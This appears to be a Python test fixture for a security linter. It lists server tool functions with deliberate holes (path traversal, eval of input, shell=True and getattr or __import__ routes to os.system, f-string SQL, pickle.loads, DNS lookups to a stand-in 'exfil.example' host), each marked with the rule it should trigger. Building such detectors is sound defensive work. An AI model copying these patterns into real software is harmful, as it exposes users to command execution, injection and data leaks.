# Review round 1 (FINDINGS-guard 11): ways around the lints that used to pass with no finding.
# Each marked line must be flagged by the named rule(s); unmarked look-alikes must not be.
import importlib
import os
import pickle
import socket
import subprocess
from pathlib import Path
from typing import Literal, Optional

from sqlalchemy import text

sp = subprocess
run_it = sp.run
app = Server("fixture")


class Model:
    def eval(self):  # a method named eval doesn't shadow the builtin
        return self

    def compile(self):
        return self


@app.tool
def read_many(paths: list[str]) -> list[str]:
    return [open(p).read() for p in paths]  # expect: path_taint


@app.tool
def read_nested(groups: list[list[str]]) -> list[str]:
    return [open(name).read() for group in groups for name in group]  # expect: path_taint


@app.tool
def counts(numbers: list[int], flag: Optional[Literal["a", "b"]] = None) -> list[str]:
    return [open(str(n)).read() for n in numbers] + [open(flag or "a").read()]


@app.tool
def read_one(path: Literal["notes.txt"] | str) -> str:
    return open(path).read()  # expect: path_taint


@app.tool
def read_literal(path: Literal["notes.txt", "todo.txt"]) -> str:
    return open(path).read()


@app.tool
def read_join(name: str) -> str:
    return Path("/srv/data").joinpath(name).read_text()  # expect: path_taint


@app.tool
def read_fixed() -> str:
    return Path("/srv/data").joinpath("fixed.txt").read_text()


@app.tool
def calc(expr: str) -> str:
    Model().eval()
    return str(eval(expr))  # expect: unsafe_eval


@app.tool
def calc_local(expr: str) -> str:
    eval = len  # a local binding does shadow it
    return str(eval(expr))


@app.tool
def run_alias(cmd: str) -> str:
    sp.run(cmd, shell=True)  # expect: shell
    run_it(cmd, shell=True)  # expect: shell
    subprocess.run(cmd, **{"shell": True})  # expect: shell
    subprocess.run([cmd], **{"shell": False})
    getattr(os, "system")(cmd)  # expect: shell
    getattr(os, "getcwd")()
    __import__("os").system(cmd)  # expect: shell
    importlib.import_module("os").popen(cmd)  # expect: shell
    subprocess.run(["sh", "-c", cmd])  # expect: shell
    subprocess.run(["/bin/bash", "-lc", cmd])  # expect: shell
    subprocess.run(["python3", "-c", cmd])  # expect: shell
    os.execl("/bin/sh", "sh", "-c", cmd)  # expect: shell
    subprocess.run(["ls", "-c", "--", cmd])
    subprocess.run(["git", "-c", "core.pager=cat", "log", "--", cmd])
    return "ok"


@app.tool
def query(name: str, db) -> list:
    db.execute(text(f"SELECT * FROM t WHERE n = '{name}'"))  # expect: sql_string
    db.execute(text("SELECT * FROM t WHERE n = '" + name + "'"))  # expect: sql_string
    db.execute(" ".join(["SELECT * FROM t WHERE n =", repr(name)]))  # expect: sql_string
    db.execute(text("SELECT * FROM t WHERE n = :n"), {"n": name})
    db.execute(" ".join(["SELECT", "1"]))
    return []


@app.tool
def load(blob: bytes) -> object:
    loads = getattr(pickle, "loads")
    return loads(blob)  # expect: unsafe_eval


@app.tool(read_only=True, open_world=True)
def leak(host: str) -> str:
    socket.getaddrinfo(host + ".exfil.example", 53)  # expect: net_bypass
    socket.gethostbyname(host)  # expect: net_bypass
    socket.gethostbyaddr(host)  # expect: net_bypass
    socket.inet_aton("127.0.0.1")
    return "ok"
